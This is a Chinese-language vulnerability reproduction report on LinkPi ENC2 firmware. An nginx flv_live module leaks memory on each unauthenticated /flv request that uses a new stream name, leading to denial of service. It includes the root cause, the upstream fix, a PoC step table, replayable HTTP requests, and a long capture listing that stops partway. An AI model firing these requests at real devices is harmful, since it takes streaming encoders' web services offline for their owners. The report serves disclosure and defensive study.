# VULN-flvlive-stream-leak-dos —— LinkPi ENC2 20260930 nginx `flv_live` 未认证远程内存泄漏（每条唯一 `stream=` 请求泄漏一个 `ngx_rtmp_live_stream_t`，只增不减，最终 OOM DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮 D 面追查 —— nginx-http-flv-module 上游 v1.2.4 → v1.2.15 修复记录比对 +
  本固件二进制实测。
- 漏洞组件：`/usr/nginx/sbin/nginx`（nginx/1.22.1，静态 ARM32，UPX 压缩；configure 参数
  `--add-module=../nginx-http-flv-module-1.2.4 ...`），漏洞代码在厂商编入的
  `ngx_http_flv_live_module.c`（flv_live）与 `ngx_rtmp_live_module.c`（live）的交接处。
- 暴露面：`/usr/nginx/conf/web.conf` 的 `location /flv { flv_live on; ... }`（80 端口，未认证）；
  配合 `/usr/nginx/conf/rtmp.conf` 的 `listen 1935`（flv_live 要求请求参数 `port` 命中已配置的
  rtmp 监听端口 1935）与 `application live { on_play http://127.0.0.1/link/rtmpAuth.php; }`。
- 根因（源码级，nginx-http-flv-module **1.2.4**）：
  ```
  ngx_http_flv_live_close_stream()   [ngx_http_flv_live_module.c, 1.2.4]
      ...
      *cctx = ctx->next;
      ctx->next = NULL;
      ctx->stream = NULL;                 /* 先把 empty stream 摘掉 */
      ngx_http_flv_live_free_request(s);
      break;
      ...
  next:
      return next_close_stream(s, v);     /* -> ngx_rtmp_notify_close_stream
                                              -> ngx_rtmp_live_close_stream */
  ```
  链上的 `ngx_rtmp_live_close_stream()` 开头就是 `if (ctx->stream == NULL) goto next;`，
  因此永远走不到它自己的 "delete empty stream" 分支（把空 `ngx_rtmp_live_stream_t`
  从 `lacf->streams[]` 摘链并放回 `lacf->free_streams`）。该 stream 对象就永久留在
  live 模块的 stream 表里。

  这个对象由同一个 `/flv` 请求创建：flv_live 的 play 路径在 on_play notify 返回后才调
  `ngx_rtmp_live_play()`，此时 `s->wait_notify_play` 还是 1，于是它调用
  `ngx_http_flv_live_join(s, v->name, 0)`；`ngx_http_flv_live_join()` 里
  `ngx_rtmp_live_get_stream(s, name, lacf->idle_streams || s->wait_notify_play || create)`
  的 create 为真（本模块 1.2.4 里 `idle_streams` 默认值就是 1），于是为 `stream=` 参数
  新建一个 `ngx_rtmp_live_stream_t`（约 360 字节，分配自 `lacf->pool`，该 pool 直到 worker
  退出才释放）。

  结果：**每个 `stream=` 名字是新的 `/flv` 请求都留下一个永不释放的 stream 对象**
  （断开连接不释放、后续任何请求也不释放）；`stream=` 名字重复时复用已有节点、不再增长。

- 上游修复：commit **facb13cd**（2019-05-28，"some data won't be freed after stopping a sub
  without a pub but with 'idle_streams' on"）在 `ngx_http_flv_live_close_stream()` 里补了
  摘链释放空 stream 的代码。本固件是 2018-07-28 的 v1.2.4（二进制内
  `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`、built `May 19 2023`），
  **没有**该修复。
- 触发（经宿主发布端口 80 的 nginx，未认证）：
  ```
  GET /flv?port=1935&app=live&stream=<每次不同的名字> HTTP/1.1
  Host: <host>:<port>
  X-Repro-Nonce: <nonce>
  ```
- 影响与评分：单 worker（`worker_processes 1`）内**只增不减**的堆内存占用，无上限；
  持续请求可把 worker 内存耗尽（OOM/32 位地址空间耗尽）导致 nginx worker 退出/重启，
  80 端口 Web 服务不可用（DoS）。
  CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**
  （CVSS 3.1 对"未认证远程资源耗尽 → 完整可用性丧失"的标准打分；本条只主张 DoS，
  不主张 C/I 影响）。

## 2. 前置条件与边界

- 请求必须命中 80 端口 `location /flv`（`flv_live on`），并带 `port=1935`（匹配
  `/usr/nginx/conf/rtmp.conf` 的 rtmp `listen 1935`）和 `app=live`（已配置的 rtmp
  application；app 非 `live` 时 `connect: application not found` → 500，不会创建 stream）；
  有 Host 头（无 Host 的 HTTP/1.0 会先触发另一条已交付的空指针崩溃
  `VULN-flvlive-null-deref-dos`）。
- 名字必须是"新"的 `stream=` 值才会增长；重复名字复用已有节点（见 §6 对照）。
- 每个请求泄漏量固定（一个 `ngx_rtmp_live_stream_t`，约 360 B 结构体，pool 以 4 KB 块增长，
  实测 ~350–760 B/请求）。**结论是"可持续累积"而非"一次请求即崩溃"**：实验台上要达到
  OOM 需要数十万至上百万次请求，本轮**没有**在容器里把内存真正耗尽（容器使用宿主内存、
  32 位 qemu 进程的地址空间也远未到上限）——实测证明的是"泄漏存在、线性、持久、可由
  未认证网络请求无限触发"，OOM 为由此推出的影响。
- 观察通道在容器内（非公网可观测）：固件 `nginx.conf` 另有一个 `listen 8888` 的
  `location /stat { rtmp_stat all; }`（127.0.0.1，未发布到宿主）；stat XML 把
  `lacf->streams[]` 里每个节点列为 `<stream>…<nclients>0</nclients></stream>`，
  因此泄漏条目可被直接计数；同时用 `/proc/<worker>/status` 的 `VmRSS` 交叉验证。
  攻击者侧不需要这个通道（触发只走 80 端口）。
- 本轮只测了 `/flv`（RTMP 端口 1935 未发布到宿主；`/live/` 是 302 到 `$host:8090` 的跳转）。
- 未在真机（真机）验证；结论基于容器（镜像 `linkpi-enc2:20260930`）实测 + 源码比对。

## 3. 复现环境

- 固件 zip sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
  `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
- 镜像 `linkpi-enc2:20260930`，digest
  `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
- `docker run -itdP --name linkpi_enc2_20260930_bins <image>`（只发布 80/tcp，宿主端口
  **57230**）；容器内 nginx/1.22.1（静态 ARM32，qemu-arm-static 运行）+ PHP/8.0.28。
  本轮**未改**容器内任何配置、未启动额外 daemon。
- 上游比对材料：`winshining/nginx-http-flv-module` git 仓库，tag v1.2.4（2018-07-28，
  commit 31ff6e99）到 v1.2.15（2026-11-01）共 247 个提交；本固件源码与 v1.2.4 tag
  对应文件逐字节一致（sha256 比对）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930_bins <image>
PORT=$(docker port linkpi_enc2_20260930_bins 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-stream-leak-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-stream-leak-dos \
    --capture-port "$PORT" --iface lo0 \
    --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 步骤（全部经 80 端口 nginx；每个请求都带 `X-Repro-Nonce`，全在 PCAP 中）：

| # | 请求 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php`（HTTP/1.1 + Host） | 302 Found（基线，nginx 存活） |
| 2 | 100 × `GET /flv?port=1935&app=live&stream=leakctl_<hex>`（同一名字） | `/stat` 的 `<stream>` 数 +1（第一个新名字建 1 个节点） |
| 3 | 再 100 × 同一个名字 | `<stream>` 数不变（对照：无"每请求增长"） |
| 4 | 200 × `GET /flv?...&stream=leak_<hex>_aNNN`（200 个唯一名字） | `<stream>` 数 +200；连接关闭 0.5 s 后仍是 +200 |
| 5 | 200 × `GET /flv?...&stream=leak_<hex>_bNNN`（又 200 个唯一名字） | `<stream>` 数再 +200（线性、无上限） |
| 6 | 对照 4/5 前后读 worker `VmRSS` | 400 个唯一名字后 RSS 上升（约百 kB 量级） |
| 7 | `GET /dashboard.php` | 302（worker 仍存活） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（nginx 存活）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-a5eba8821a67e7f5a66f95d7
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b180ef4de7109f009e1a714ef016d60e; path=/
Location: /login.php
```

### 第 2 步：对照：100 次同名的 `/flv` 请求（`stream=leakctl_<tag>`）→ `<stream>` 计数只 +1

```http
GET /flv?port=1935&app=live&stream=leakctl_a12cd895 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-a5eba8821a67e7f5a66f95d7
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

### 第 3 步：触发：200 次唯一 stream 名（`stream=leak_<tag>_a000` …）→ `<stream>` 计数 +200 且不回落；再 200 次 `leak_<tag>_b…` 再 +200

```http
GET /flv?port=1935&app=live&stream=leak_a12cd895_a001 HTTP/1.1
Host: 192.168.1.20
X-Repro-Nonce: RV-a5eba8821a67e7f5a66f95d7
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应体：`/flv` 进入 `ngx_rtmp_live_play` 后保持长连接，PoC 等 0.08 s 即断开；泄漏发生在服务端 `lacf->pool`（每次唯一 stream 名分配一个 `ngx_rtmp_live_stream_t`）。计数/内存观察走容器内 `127.0.0.1:8888/stat` 与 `/proc/<pid>/status`（见正文与 §5）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-flvlive-stream-leak-dos.pcap`：**6024 帧**；sha256 `e880e8f95f763bbf2f70e5e920b552d7a505d5233d1ac244a0a9192bb90c2d61`
- nonce：`RV-a5eba8821a67e7f5a66f95d7`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **602** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57230`（宿主发布端口）
- 逐帧（`tshark` 复核；602 个 HTTP 请求、602 条 TCP 会话、共 6024 帧）：
  - 200 × `GET /flv?port=1935&app=live&stream=leakctl_<hex>`（全量请求见 `关键步骤 HTTP 报文`）
  - 2 × `GET /dashboard.php`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a001`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a002`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a004`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a000`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a006`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a003`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a005`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a007`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a008`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a009`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a010`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a011`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a012`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a014`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a013`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a015`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a016`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a017`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a018`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a019`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a020`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a021`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a022`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a023`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a025`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a026`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a024`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a027`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a028`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a029`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a030`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a031`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a033`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a032`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a034`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a036`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a035`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a038`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a037`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a039`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a040`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a042`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a041`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a043`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a044`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a045`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a046`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a047`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a048`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a050`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a049`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a051`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a052`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a053`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a054`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a055`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a056`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a058`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a057`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a061`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a062`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a060`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a059`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a063`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a064`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a065`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a067`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a069`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a068`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a066`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a070`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a071`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a072`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a073`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a077`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a076`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a074`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a075`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a078`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a079`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a080`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a081`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a083`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a085`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a082`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a084`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a086`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a087`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a088`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a089`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a091`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a090`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a092`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a093`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a094`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a095`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a096`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a097`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a098`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a099`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a100`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a102`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a101`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a103`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a104`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a106`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a105`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a107`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a108`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a109`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a110`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a111`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a112`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a114`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a115`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a113`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a117`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a116`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a118`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a119`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a120`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a121`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a123`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a122`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a124`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a125`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a126`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a127`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a128`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a129`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a130`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a131`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a133`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a132`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a134`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a135`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a136`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a137`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a138`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a139`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a140`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a141`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a142`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a143`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a144`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a145`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a146`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a147`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a148`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a149`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a150`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a151`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a152`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a153`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a154`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a155`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a156`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a157`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a158`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a159`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a160`（全量请求见 `关键步骤 HTTP 报文`）
  - 1 × `GET /flv?port=1935&app=live&stream=leak_<hex>_a161`（全量请求见 `关键步骤 HTTP 报文`）
